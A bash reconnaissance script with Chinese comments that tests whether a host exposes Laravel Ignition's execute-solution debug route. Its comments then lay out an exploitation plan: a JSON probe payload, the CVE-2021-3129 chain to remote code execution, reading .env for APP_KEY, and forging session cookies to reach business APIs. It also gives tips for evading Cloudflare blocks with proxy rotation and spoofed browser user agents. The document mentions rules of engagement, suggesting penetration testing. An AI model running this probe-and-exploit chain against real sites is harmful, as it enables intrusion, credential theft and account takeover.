#!/usr/bin/env bash
# Laravel Ignition 生产启用判定（只读，零凭据）
# 用法: bash laravel_ignition_probe.sh <HOST> [PROXY] [UA]
# 原理: Laravel 的 MethodNotAllowedHttpException 只在【路由命中但 HTTP 方法不匹配】时抛出；
#       nginx 对未匹配 URI 直接返回原生 404。因此「候选路径 405 + Allow: POST」与
#       「同前缀随机路径 404/548B nginx 原生页」同时成立 ⇒ 该路由真实注册在 Laravel 路由表中。
set -u
HOST="${1:?usage: $0 <HOST> [PROXY] [UA]}"
PROXY="${2:-}"
UA="${3:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
PX=(); [ -n "$PROXY" ] && PX=(-x "$PROXY")
C=(curl -sS "${PX[@]}" -k --tlsv1.2 --max-time 25 -A "$UA")

echo "=== [1] 候选路由（正测）: /_ignition/execute-solution"
"${C[@]}" -D - -o /tmp/ign.body "https://$HOST/_ignition/execute-solution" \
  | sed -n '1p;/^[Aa]llow:/p;/^[Cc]ontent-[Tt]ype:/p'
echo "bytes: $(wc -c < /tmp/ign.body)  body: $(head -c 200 /tmp/ign.body)"
# 判据: 405 + allow: POST + body 含 "The GET method is not supported for this route. Supported methods: POST."

echo
echo "=== [2] 同前缀负控: /_ignition/zz-nonexist（排除 _ignition/* 前缀兜底）"
"${C[@]}" -o /tmp/ign.neg -w 'HTTP %{http_code} / %{size_download}B\n' \
  "https://$HOST/_ignition/zz-nonexist"
grep -qi 'nginx' /tmp/ign.neg && echo "body: nginx 原生 404 页 ✔"
# 判据: 404 / 548B + <title>404 Not Found</title> + nginx。

echo
echo "=== [3] 应用层正控（证明站点活着、不是全站 404/403）"
"${C[@]}" -o /dev/null -w 'GET /wholesale/register -> HTTP %{http_code} / %{size_download}B\n' \
  "https://$HOST/wholesale/register"

echo
echo "=== [4] 同族路由: /_ignition/update-config"
"${C[@]}" -o /dev/null -w 'HTTP %{http_code} / %{size_download}B\n' \
  "https://$HOST/_ignition/update-config"
# 判据: 同为 405（同族调试路由）。

echo
echo "=== [5] 同 webroot 结构性对照（可选，两 vhost 各自跑一次取 md5）"
"${C[@]}" "https://$HOST/mix-manifest.json" -o /tmp/mix.json -w 'mix-manifest -> %{http_code} / %{size_download}B ' ; md5sum /tmp/mix.json
# 两个疑似同一部署的 vhost 该文件 md5 相同 ⇒ 同一 webroot，不能解释为「两套独立部署」。

# ---------------------------------------------------------------------------
# 判读表
#   405 / ~1005B + allow: POST + Laravel 文案   ⇒ Ignition 组件在生产启用、execute-solution 路由暴露
#   404 / 548B + nginx 原生页                   ⇒ 路由不存在（本条不成立）
#   403 / 548B（含 / 、静态资源也 403）          ⇒ 出口 IP 被 Cloudflare/边缘封禁，换代理池节点重试，不要当阴性
#   502/000                                    ⇒ 代理或 TLS 通道问题，先换直连/换出口复测
#
# ---------------------------------------------------------------------------
# 后续利用路径（本条目【未】证实，执行前需过 RoE；含写操作）
# 0) 方法保真标定（关键！本轮最大坑：POST 被链路降级成 GET，回包一直是 "GET method not supported"）
#    curl -X POST https://$HOST/api/v1/token -d '' -H 'Accept: application/json'  # 期望 422（空体校验）
#    curl -X POST https://$HOST/wholesale/login -d ''                             # 期望 419（CSRF）
#    两者任一成立才说明 POST 真送达应用层；否则所有 POST 结论都是假的。
# 1) 坏类名探针: POST /_ignition/execute-solution
#    {"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
#     "parameters":{"variableName":"x","viewFile":"<不存在路径>"}}
#    回 "solution class not found" ⇒ 组件在但不接受外部 solution；
#    回文件相关错误 ⇒ MakeViewVariableOptionalSolution 可用，进入 CVE-2021-3129 链。
# 2) 按 CVE-2021-3129 顺序：只读文件（如 /etc/hostname）→ 日志投毒/phar 反序列化 → RCE → 读 .env 取 APP_KEY。
# 3) 拿到 APP_KEY 后可伪造 Laravel session cookie（如 *_pin_session）直取业务接口；本条目标曾计划走 /api/app/apply。
#
# ---------------------------------------------------------------------------
# 环境/坑
# · 该族目标前置 Cloudflare，出口 IP 一轮高强度探测后会被全站 403（连 / 与静态资源都 403/548B）；
#   出现全站 403 时先换代理节点，并用 [3] 正控确认站点可达，再判阴性。
# · 必须带浏览器 UA；curl 建议 --tlsv1.2。
# · 若目标有多个 vhost 指向同一 webroot，任一 vhost 命中即可横向复测另一 vhost（本例 b2b 侧逐字同形）。